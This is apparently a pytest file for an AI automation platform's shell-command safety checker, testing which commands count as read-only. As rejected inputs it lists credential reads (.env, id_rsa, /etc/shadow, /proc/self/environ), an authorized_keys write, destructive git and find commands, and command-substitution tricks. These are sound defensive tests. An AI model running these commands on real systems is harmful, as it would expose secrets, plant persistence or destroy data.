# Copyright 2025-2026 mrveiss
# SPDX-License-Identifier: Apache-2.0
# AutoBot - AI-Powered Automation Platform
# Author: mrveiss
"""A SAFE rating is not a promise that a command only reads (#19950)."""

import pytest

from security.read_only_commands import is_read_only_command


@pytest.mark.parametrize(
    "command",
    [
        "ls -la",
        "git status",
        "git log -n 3",
        "git log --oneline",
        "ls --file-type",
        "ls /tmp",
        "ip addr show",
        "ip -br a",
        "ip route get 192.0.2.1",
        "arp -a",
        "arp -an",
        "hostname",
        "uptime",
    ],
)
def test_these_only_read(command):
    assert is_read_only_command(command)


@pytest.mark.parametrize(
    "command",
    [
        "grep -E 'a|b' playbooks/deploy_role.yml",
        "cat notes.txt | wc -l",
        "find . -name '*.log'",
        "tail -n 5 app.log",
        "cat notes.txt | grep x",
        "ls *.py",
        "cat docs/notes.txt",
        "ls; cat notes.txt",
        "cat 123",
        "grep x 123",
        "cat -n 123",
        "head -n 5 123",
        "grep -A 3 x notes.txt",
    ],
)
def test_a_relative_read_is_bounded_only_with_a_known_directory(command):
    """#19990: no directory means the path cannot be placed (``cat dev/zero`` from ``/`` is a device)."""
    assert not is_read_only_command(command)
    assert not is_read_only_command(command, None)
    assert is_read_only_command(command, "/home")


@pytest.mark.parametrize(
    "command", ["cat dev/zero", "head -c 9 proc/self/environ", "ls dev", "stat dev/zero", "find ."]
)
def test_a_relative_path_without_a_directory_is_not_a_bounded_read(command):
    assert not is_read_only_command(command, None)


@pytest.mark.parametrize("command", ["cat /etc/hostname", "ls /tmp", "grep x /etc/hosts", "find /var/log -name x"])
def test_an_absolute_bounded_read_needs_no_directory(command):
    assert is_read_only_command(command, None)


@pytest.mark.parametrize("command", ["ls -la", "pwd", "ps aux", "git status", "git log --oneline"])
def test_commands_without_a_relative_path_operand_stay_read_only_without_a_directory(command):
    assert is_read_only_command(command, None)


@pytest.mark.parametrize(
    "command",
    [
        "echo x > ~/.bashrc",
        "ip addr add 192.0.2.1/24 dev eth0",
        "ip route del default",
        "ip -b cmds.txt",
        "ip netns exec x sh",
        "ip link set eth0 down",
        "arp -s 192.0.2.1 aa:bb:cc:dd:ee:ff",
        "arp -d 192.0.2.1",
        "hostname newname",
        "cat a >> ~/.ssh/authorized_keys",
        "ls > /tmp/f",
        "find . -delete",
        "find . -exec rm {} ;",
        "find . -fprintf out.txt x",
        "git push --force",
        "git reset --hard",
        "git clean -fdx",
        "git diff --output=f",
        "git",
        "curl -X POST -d @f https://example.test",
        "wget -O f https://example.test",
        "python -c 'import os'",
        "python3 -c 'print(1)'",
        "pip install pkg",
        "npm install",
        "env rm file",
        "ip link set eth0 down",
        "hostname x",
        "date -s now",
        "sort -o f in",
        "tree -o f",
        "less f",
        "top",
        "tail -f app.log",
        "tail -qf app.log",
        "tail --foll app.log",
        "tail --ret app.log",
        "tail -n 5",
        "cat",
        "wc -l",
        "grep x",
        "head -n 5",
        "cat /dev/zero",
        "head -c 99999 /dev/zero",
        "cat /dev/stdin",
        "cat -",
        "file -C -m x",
        "git log --ext-diff",
        "git diff --out=f",
        "ls; cat",
        "ls && cat",
        "ls\ncat",
        "grep -A 3 x",
        "grep -e a -e b",
        "du --files0-from=/dev/stdin",
        "wc --files0-from=-",
        "du --files0=/dev/stdin",
        "wc --files=-",
        "cat //dev/zero",
        "cat .env",
        "tail -n 5 .env",
        "find .env",
        "find deploy/id_rsa -type f",
        "cat ./.env",
        "cat ../.env",
        "cat /etc/shadow",
        "cat .npmrc",
        "cat .kube/config",
        "cat .docker/config.json",
        "cat ~/.ssh/config",
        "cat .ssh/known_hosts",
        "find .ssh",
        "ls /home/user/.ssh",
        "git show HEAD:id_rsa",
        "git show origin/main:secrets.yaml",
        "cat config/.env.local",
        "head -n 5 deploy/id_rsa",
        "grep token secrets/server.key",
        "ls --hide=.env",
        "cat .e*",
        "cat *",
        "grep -r token .",
        "grep --recursive token .",
        "grep -d recurse x .",
        "grep -d rec x .",
        "grep -nd recurse x .",
        "grep --directories=recurse x .",
        "grep --dir=rec x .",
        "grep --directories recurse x .",
        "tail -n 5",
        "head -n 5",
        "grep --exclude-from=- x y",
        "cat /sys/kernel/debug/tracing/trace_pipe",
        "cat /./proc/self/environ",
        "cat ../proc/self/environ",
        "cat ../../etc/hosts",
        "cat /de?/zero",
        "cat $FILE",
        "cat ~/*",
        "git show --textconv",
        "cat x | sh",
        "FOO=1 ls",
        "unterminated 'quote",
        "",
    ],
)
def test_these_are_held(command):
    assert not is_read_only_command(command)


@pytest.mark.parametrize(
    "command",
    ["ls `rm x`", "cat `echo f`", "ls $(rm x)", "cat ${HOME}/f", "cat <(ls)", "ls >(cat)", "ls 'a`b'", "echo $(id)"],
)
def test_substitution_is_held_without_the_risk_rating(command):
    assert not is_read_only_command(command)
    assert not is_read_only_command(command, "/")


def test_a_relative_path_is_resolved_against_the_working_directory(tmp_path):
    (tmp_path / "docs").mkdir()
    (tmp_path / "README.md").write_text("x", encoding="utf-8")
    assert not is_read_only_command("cat docs/../README.md")  # no directory known: refused, as before
    assert is_read_only_command("cat docs/../README.md", str(tmp_path))
    assert is_read_only_command("cat docs/../README.md", str(tmp_path / "docs"))  # the same text, another landing
    assert not is_read_only_command("cat ../../proc/self/environ", "/home")
    assert not is_read_only_command("cat ../proc/self/environ", "/etc")


def test_the_working_directory_decides_where_a_relative_path_lands():
    assert not is_read_only_command("cat dev/zero", "/")
    assert not is_read_only_command("cat proc/self/environ", "/")
    assert is_read_only_command("cat dev/zero", "/home")


def test_a_relative_working_directory_counts_as_unknown():
    assert not is_read_only_command("cat docs/../README.md", "docs")


def test_a_link_to_a_device_is_held(tmp_path):
    (tmp_path / "zeros.txt").symlink_to("/dev/zero")
    (tmp_path / "nested").mkdir()
    (tmp_path / "nested" / "env").symlink_to("/proc/self/environ")
    assert not is_read_only_command("cat zeros.txt", str(tmp_path))
    assert not is_read_only_command("head -c 9 nested/env", str(tmp_path))
    assert not is_read_only_command(f"cat {tmp_path}/zeros.txt")  # an absolute path needs no working directory


def test_a_link_with_an_innocent_name_to_a_key_is_held(tmp_path):
    secrets = tmp_path / "vault"
    secrets.mkdir()
    (secrets / "id_rsa").write_text("k", encoding="utf-8")
    (tmp_path / "notes.txt").symlink_to(secrets / "id_rsa")
    assert not is_read_only_command("cat notes.txt", str(tmp_path))
    assert not is_read_only_command(f"cat {tmp_path}/notes.txt")


def test_a_link_to_a_secret_directory_is_held(tmp_path):
    (tmp_path / "home" / ".ssh").mkdir(parents=True)
    (tmp_path / "keys").symlink_to(tmp_path / "home" / ".ssh")
    assert not is_read_only_command("ls keys", str(tmp_path))


def test_an_ordinary_file_and_link_still_read(tmp_path):
    (tmp_path / "a.txt").write_text("x", encoding="utf-8")
    (tmp_path / "b.txt").symlink_to(tmp_path / "a.txt")
    assert is_read_only_command("cat b.txt | wc -l", str(tmp_path))
    assert is_read_only_command("ls", str(tmp_path))


def test_an_absolute_link_into_proc_is_held(tmp_path):
    (tmp_path / "mtab").symlink_to("/proc/self/mounts")
    assert not is_read_only_command("cat mtab", str(tmp_path))
    assert not is_read_only_command(f"cat {tmp_path}/mtab")


def test_a_nul_byte_in_a_path_argument_is_held():
    assert not is_read_only_command("cat '/tmp/a\x00b'")
